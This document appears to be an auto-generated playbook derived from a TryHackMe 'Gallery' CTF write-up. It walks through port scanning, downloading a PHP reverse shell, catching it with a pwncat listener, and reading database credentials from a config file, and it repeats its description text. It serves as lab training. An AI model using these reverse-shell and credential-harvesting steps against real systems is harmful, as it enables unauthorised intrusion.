# Gallery

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-C9FA76B352BB4D83`
> Repository: siunam321/CTF-Writeups
> Original path: TryHackMe/Gallery/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Gallery/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This is my first writeup, so if there are any misleading information or mistakes, I sincerely apologize to you! In this TryHackMe room, Gallery difficulty is rated at Easy, which wonderful for beginners like me! Lol What you will learn: 1. Basic SQL Injection 2. Linux Privilege Escalation

## Concept

This is my first writeup, so if there are any misleading information or mistakes, I sincerely apologize to you! In this TryHackMe room, Gallery difficulty is rated at Easy, which wonderful for beginners like me! Lol What you will learn: 1. Basic SQL Injection 2. Linux Privilege Escalation

## Objective

Reproduce the documented solution for Gallery and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

nmap, wget, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

**Expected:** ┌──(root💀nam)-[~/thm/ctf/Gallery/writeups]
└─# rustscan --ulimit 5000 -t 2000 --range 1-65535 -a $IP -- -sC -sV -oN scanning/rustscan.txt
.----. .-. .-. .----..---.  .----. .---.   .--.  .-. .-.
| {}  }| { } |{ {__ {_   _}{ {__  /  ___} / {} \ |  `| |
| .-. \| {_} |.-._} } | |  .-._} }\     }/  /\  \| |\  |
`-' `-'`-----'`----'  `-'  `----'  `---' `-'  `-'`-' `-'
The Modern Day Port Scanner.
________________________________________
: https://discord.gg/GFrQsGy           :
: https://github.com/RustScan/RustScan :
 --------------------------------------
😵 https://admin.tryhackme.com

[~] The config file is expected to be at "/root/.rustscan.toml"
[~] Automatically increasing ulimit value to 5000.
Open {target_ip}:80
Open {target_ip}:8080
[~] Starting Script(s)
[>] Script to be run Some("nmap -vvv -p {{port}} {{ip}}")

[~] Starting Nmap 7.92 ( https://nmap.org ) at 2022-04-27 04:54 EDT
NSE: Loaded 155 scripts for scanning.
NSE: Script Pre-scanning.
NSE: Starting runlevel 1 (of 3) scan.
Initiating NSE at 04:54
Completed NSE at 04:54, 0.00s elapsed
NSE: Starting runlevel 2 (of 3) scan.
Initiating NSE at 04:54
Completed NSE at 04:54, 0.00s elapsed
NSE: Starting runlevel 3 (of 3) scan.

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** ┌──(root💀nam)-[~/thm/ctf/Gallery]
└─# wget https://raw.githubusercontent.com/pentestmonkey/php-reverse-shell/master/php-reverse-shell.php

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

**Expected:** ┌──(root💀nam)-[~/thm/ctf/Gallery]
└─# pwncat-cs -l {target_ip} 4444                                                                     
[06:12:21] Welcome to pwncat 🐈!                                                                          __main__.py:164
[06:12:44] received connection from {target_ip}:57072                                                         bind.py:84
[06:12:49] {target_ip}:4444: upgrading from /bin/dash to /bin/bash                                        manager.py:957
[06:12:51] {target_ip}:57072: registered new host w/ db                                                   manager.py:957
(local) pwncat$                                                                                                          
(remote) www-data@gallery:/$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

**Expected:** (remote) www-data@gallery:/home/mike$ ls -la
total 44
drwxr-xr-x 6 mike mike 4096 Aug 25  2021 .
drwxr-xr-x 4 root root 4096 May 20  2021 ..
-rw------- 1 mike mike  135 May 24  2021 .bash_history
-rw-r--r-- 1 mike mike  220 Apr  4  2018 .bash_logout
-rw-r--r-- 1 mike mike 3772 May 20  2021 .bashrc
drwx------ 3 mike mike 4096 May 20  2021 .gnupg
drwxrwxr-x 3 mike mike 4096 Aug 25  2021 .local
-rw-r--r-- 1 mike mike  807 Apr  4  2018 .profile
drwx------ 2 mike mike 4096 May 24  2021 documents
drwx------ 2 mike mike 4096 May 24  2021 images
-rwx------ 1 mike mike   32 May 14  2021 user.txt

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
(remote) www-data@gallery:/var/www/html/gallery$ cat initialize.php 
'-1','firstname'=>'---redacted---','lastname'=>'','username'=>'---redacted---','password'=>'---redacted---','last_login'=>'','date_updated'=>'','date_added'=>'');

if(!defined('base_url')) define('base_url',"http://" . $_SERVER['SERVER_ADDR'] . "/gallery/");
if(!defined('base_app')) define('base_app', str_replace('\\','/',__DIR__).'/' );
if(!defined('dev_data')) define('dev_data',$dev_data);
if(!defined('DB_SERVER')) define('DB_SERVER',"localhost");
if(!defined('DB_USERNAME')) define('DB_USERNAME',"---redacted---");
if(!defined('DB_PASSWORD')) define('DB_PASSWORD',"---redacted---");
if(!defined('DB_NAME')) define('DB_NAME',"gallery_db");
?>

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
(remote) www-data@gallery:/var/www/html/gallery$ mysql -u [redacted] -p gallery_db
Enter password: 
<REDACTED_SECRET> table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 365
Server version: 10.1.48-MariaDB-0ubuntu0.18.04.1 Ubuntu 18.04

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [gallery_db]>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `TryHackMe/Gallery/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/TryHackMe/Gallery/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
